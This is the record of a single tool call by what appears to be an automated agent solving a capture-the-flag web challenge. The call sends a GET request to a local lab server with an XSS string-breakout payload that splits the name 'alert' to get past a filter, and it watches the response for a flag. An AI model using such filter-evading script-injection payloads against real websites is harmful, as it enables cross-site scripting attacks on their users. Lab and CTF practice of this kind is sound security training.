# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, if response differs from TypeError (contains flag or different image) then breakout succeeded; same TypeError means eval order prevents user code execution","directly_call_identifier":"string_breakout_alert_call","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"FLAG","method":"GET","query-params":"name=\";self[\"al\"+\"ert\"](\"XSS\");","redirect-times":3,"show-request":"yes","timeout":15,"url":"http://127.0.0.1:32801/page"}}
```

